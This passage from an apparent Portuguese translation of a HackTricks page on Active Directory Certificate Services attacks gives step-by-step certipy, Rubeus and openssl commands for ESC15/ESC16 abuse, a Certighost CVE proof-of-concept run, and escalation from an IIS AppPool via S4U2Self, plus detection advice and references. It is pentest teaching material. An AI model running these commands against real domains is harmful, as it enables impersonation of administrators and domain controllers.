- `-application-policies 'Certificate Request Agent'`: Injeta o OID `1.3.6.1.4.1.311.20.2.1`.

**Etapa 2: Use o certificado de "agente" para solicitar um certificado em nome de um usuário privilegiado alvo.** Esta etapa é semelhante a ESC3, usando como certificado de agente o certificado da Etapa 1.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Etapa 3: Autentique-se como o usuário privilegiado usando o certificado "em nome de".**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Extensão de segurança desativada na CA (globalmente) — ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Explicação

**ESC16 (elevação de privilégio devido à ausência da extensão szOID_NTDS_CA_SECURITY_EXT)** descreve a supressão da extensão SID **szOID_NTDS_CA_SECURITY_EXT** em toda a CA. Este é um indicador de configuração, não uma prova de que um certificado pode autenticar como outra conta. A personificação também exige o controle dos atributos ou do mapeamento da conta relevante, um modelo de autenticação de cliente no qual seja possível se inscrever e um caminho de mapeamento de certificado aceito pelo controlador de domínio ou serviço efetivo. Um KDC corrigido no modo de imposição total rejeita certificados sem uma extensão SID, a menos que tenham outro mapeamento forte; o procedimento Kerberos abaixo, que usa apenas UPN, aplica-se a KDCs mais antigos ou no modo de compatibilidade que ainda aceitam mapeamentos fracos. Consulte as [orientações da Microsoft sobre mapeamento de certificados e imposição](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Você também pode consultar este artigo para saber mais sobre o princípio em detalhes:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Abuso

O exemplo histórico de Kerberos usando apenas UPN abaixo é baseado na [documentação ESC16 do Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Ele exige um KDC que ainda aceite o mapeamento fraco resultante; `StrongCertificateBindingEnforcement=1` deixou de ser uma opção de substituição compatível após a atualização de segurança do Windows de 9 de setembro de 2025.<sup>[[14]](#references)</sup>

Para identificar se o ambiente dos Serviços de Certificados do Active Directory (AD CS) é vulnerável a **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Etapa 1: Leia o UPN inicial da conta da vítima (opcional — para restauração).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Etapa 2: Atualize o UPN da conta da vítima para o `sAMAccountName` do administrador alvo.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Etapa 3: (Se necessário) Obtenha as credenciais da conta da "vítima" (por exemplo, por meio de Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Etapa 4: Solicite um certificado como usuário "vítima" usando um modelo de autenticação de cliente no qual a conta possa se inscrever (por exemplo, "User"), na CA configurada para ESC16.** A CA omite a extensão de segurança SID do certificado emitido, mas isso, por si só, não estabelece um mapeamento de autenticação utilizável. Defina a variável de ambiente do cache de credenciais Kerberos (comando do shell):

```bash
export KRB5CCNAME=victim.ccache
```

Em seguida, solicite o certificado:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Etapa 5: Reverta o UPN da conta «vítima».**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Etapa 6: Em um KDC antigo ou em modo de compatibilidade que aceite esse mapeamento fraco, autentique-se como administrador de destino.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Substituição da identidade de callback por perseguição LDAP/LSA maliciosa (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Explicação

**Certighost** explora um **caminho de perseguição de inscrição / callback do AD CS** no qual a CA confia nos atributos de solicitação fornecidos pelo solicitante para resolver a identidade a ser incluída no certificado emitido. Na PoC pública, a solicitação preparada inclui:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: host/IP controlado pelo invasor com o qual a CA entrará em contato
- **`rmd`**: o **nome DNS do Controlador de Domínio de destino** a ser personificado

Se a CA seguir esse caminho, ela se conectará ao invasor por **SMB/LSA (`445`)** e **LDAP (`389`)**. O invasor usa uma **conta de máquina real** (geralmente criada por meio de **`ms-DS-MachineAccountQuota`**, cujo valor padrão permite isso) para que a sessão de callback se autentique como uma entidade válida do domínio, mas os serviços maliciosos retornam os atributos de identidade do **DC de destino** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Se a CA **não vincular criptograficamente a identidade retornada à entidade principal autenticada no callback**, ela poderá emitir um certificado para o **Controlador de Domínio** , embora a sessão tenha sido autenticada como a conta de máquina controlada pelo invasor. Isso torna o bug conceitualmente diferente do **Certifried**: em vez de reescrever atributos do AD, como `dNSHostName`, o invasor **substitui os dados de identidade durante a resolução do callback da CA**.<sup>[[2]](#references)</sup>

**Pré-requisitos úteis:**

- **Credenciais de domínio** com poucos privilégios
- Possibilidade de **criar ou reutilizar uma conta de computador**
- Conectividade de rede da **CA** às **portas `389` e `445`** controladas pelo invasor
- Caminho de solicitação da CA vulnerável / sem correção (a atualização da Microsoft de **14 de julho de 2026** adicionou **validação de DC para `cdc`** e uma **comparação de SID resolvido**)

O **`.pfx`** resultante pode então ser usado para **PKINIT**, produzindo um **`.ccache`** e, no fluxo da PoC publicada, o **hash NT do DC de destino**, o que normalmente é suficiente para **comprometer totalmente o domínio**.

### <span class="translation-source-anchor" id="abuse-9"></span>Abuso

A PoC pública automatiza toda a cadeia:<sup>[[1]](#references)</sup>

1. Criar ou reutilizar uma **conta de máquina** controlada pelo invasor.
2. Iniciar **listeners LDAP e SMB/LSA maliciosos** nas portas `389` e `445`.
3. Envie uma solicitação de certificado contendo os atributos **`cdc`** e **`rmd`** controlados pelo invasor.
4. Faça a CA se autenticar nos listeners maliciosos como a conta de máquina controlada, mas responda às consultas de identidade com os atributos do **DC de destino** .
5. Receba um **certificado de DC** assinado pela CA e use-o para **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Opções úteis de execução do PoC:

- `--listener <ip>`: escolha explicitamente o IP de callback anunciado em `cdc`
- `--computer-name <NAME$>`: reutilize uma conta de máquina existente em vez de criar uma nova

**Observações operacionais:**

- O PoC precisa de **root** porque se vincula às **portas privilegiadas** `389` e `445`.
- A exploração bem-sucedida grava localmente um **DC `.pfx`** e um **Kerberos `.ccache`** .
- Como o certificado é mapeado para uma **conta de Controlador de Domínio**, as ações subsequentes podem incluir **autenticação Kerberos baseada em certificado**, **DCSync** e a reutilização do **hash NT da máquina** recuperado.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Inscrição da AppPool do IIS para Administrador no mesmo host

Um pool do IIS executado como `ApplicationPoolIdentity` usa a **conta de computador** do host para acessar recursos de rede. Portanto, a execução de código como `IIS AppPool\<POOL>` continua com poucos privilégios no token local, mas pode enviar uma solicitação ao AD CS que a CA autentica como `HOST$`; essa é uma transição de identidade de saída, não uma representação de token nem uma elevação local no estilo Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Essa cadeia exige um host IIS associado ao domínio, uma CA corporativa acessível por RPC, um modelo de autenticação de máquina publicado para o qual o computador tenha direitos de inscrição, suporte a PKINIT e conectividade com KDC/SMB. Uma identidade de pool personalizada altera o principal de saída; portanto, confirme que o pool realmente usa `ApplicationPoolIdentity` antes de presumir que seja `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Inscrição com chave controlada pelo invasor

Gere o par de chaves e a CSR fora do servidor IIS e mantenha a chave privada. Envie **somente a CSR** a partir do worker comprometido. O [PoC ASPX Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) instancia `CertificateAuthority.Request`, define `CertificateTemplate:Machine`, chama `ICertRequest::Submit` e retorna o certificado emitido. Use a string de configuração da CA `CAHOST\CA-NAME`; um modelo `Machine` normal constrói o assunto a partir do AD, portanto não são necessários dados de assunto/SAN fornecidos pelo solicitante.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Combine o certificado retornado com a **chave correspondente mantida**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` só funciona quando o Windows já consegue associar o certificado a uma chave privada acessível; para arquivos PEM separados, crie explicitamente um PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Use o PFX para PKINIT e mantenha o TGT de computador retornado em base64, em vez de injetá-lo imediatamente:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self e substituição de serviço no mesmo host

S4U2Self permite que um serviço obtenha um tíquete **para si mesmo** contendo os dados de autorização de outro usuário. Com o TGT do computador, o Rubeus pode solicitar esse tíquete para um usuário privilegiado, reescrever o nome do serviço no KRB-CRED retornado para CIFS e injetá-lo. Esta é a primitiva local de “delegar para si mesmo”: ela não requer S4U2Proxy nem uma entrada `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

O tíquete substituído só pode ser usado por serviços na **mesma conta/chave de computador** (aqui, CIFS em `HOST`). Ele não é um tíquete de Administrador reutilizável em outras máquinas do domínio. Além disso, o resultado demonstrado é o acesso privilegiado a SMB/sistema de arquivos como Administrador; obter um processo local `NT AUTHORITY\SYSTEM` ainda exige uma etapa separada de execução remota.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Detecção e reforço da segurança

- Na CA, correlacione os eventos dos Serviços de Certificados **4886** (solicitação recebida) e **4887** (emitido) para identificar solicitações inesperadas de modelos `Machine` feitas por contas de servidor IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Nos DCs, o evento **4768** inclui campos de certificado quando é usada a pré-autenticação por certificado; gere alertas para solicitações PKINIT de TGT incomuns feitas por contas de servidores Web. Em seguida, examine as solicitações **4769** que envolvam uma identidade privilegiada representada e o mesmo host. Como o Rubeus `/altservice` reescreve o nome do serviço no KRB-CRED no lado do cliente, não exija que o nome do serviço 4769 no lado do DC seja `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Procure por `w3wp.exe` acessando endpoints RPC da CA, criação inesperada de arquivos ASPX, acesso a compartilhamentos administrativos autenticado por Kerberos e atividade de extração de segredos. Restrinja, sempre que possível, o acesso da camada de aplicativos à CA por RPC, ao KDC e a SMB; remova direitos de inscrição de computadores ou modelos de autenticação de máquina que não sejam operacionalmente necessários.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Comprometimento de florestas com certificados explicado na voz passiva

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Quebra de relações de confiança entre florestas por CAs comprometidas

A configuração para **inscrição entre florestas** é relativamente simples. O **certificado da CA raiz** da floresta de recursos é **publicado nas florestas de contas** pelos administradores, e os certificados da **CA corporativa** da floresta de recursos são **adicionados aos contêineres `NTAuthCertificates` e AIA em cada floresta de contas**. Para esclarecer, essa configuração concede à **CA da floresta de recursos controle completo** sobre todas as outras florestas para as quais ela gerencia a PKI. Se essa CA for **comprometida por invasores**, eles poderão **forjar** certificados para todos os usuários das florestas de recursos e de contas, rompendo assim o limite de segurança da floresta.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Privilégios de inscrição concedidos a entidades estrangeiras

Em ambientes com várias florestas, é preciso ter cautela com CAs corporativas que **publicam modelos de certificado** que permitem a **usuários autenticados ou entidades estrangeiras** (usuários/grupos externos à floresta à qual a CA corporativa pertence) ter **direitos de inscrição e edição**.\
Após a autenticação através de uma relação de confiança, o AD adiciona o **SID de Usuários Autenticados** ao token do usuário. Assim, se um domínio tiver uma CA corporativa com um modelo que **permite direitos de inscrição a Usuários Autenticados**, um usuário de outra floresta poderá potencialmente **se inscrever no modelo**. Da mesma forma, se um modelo **conceder explicitamente direitos de inscrição a uma entidade estrangeira**, será criada uma **relação de controle de acesso entre florestas**, permitindo que uma entidade de uma floresta **se inscreva em um modelo de outra floresta**.

Ambos os cenários levam a um **aumento da superfície de ataque** de uma floresta para outra. Um atacante poderia explorar as configurações do modelo de certificado para obter privilégios adicionais em um domínio estrangeiro.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Repositório de PoC de aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n – análise técnica do Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – Blog da SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: abuso dos Serviços de Certificados do Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, interface gráfica do BloodHound, novos métodos de autenticação e solicitação e muito mais](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Credenciais Shadow: abuso do mapeamento de contas por confiança em chave para assumir contas](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – A história do uso (indevido) de chaves aprimoradas](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – retransmissão para os Serviços de Certificados do AD por RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: acesso ao shell da CA do ADCS com YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – Técnica de abuso ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – Técnica de abuso ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki do Certipy – Escalonamento de privilégios (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: não é apenas mais um ESC do AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: configuração incorreta e exploração](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Revisitando “Delegue a si mesmo”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC de inscrição no AD CS pelo IIS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Escalonamento de privilégios do IIS AppPool por meio do endpoint RPC do AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Identidades de pools de aplicativos](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Especificações abertas da Microsoft – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – comando pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Serviços de Certificação de Auditoria](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Evento 4768: Foi solicitado um tíquete de autenticação Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Evento 4769: Foi solicitado um tíquete de serviço Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – Kit de ferramentas de exploração do AD CS para PowerShell](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
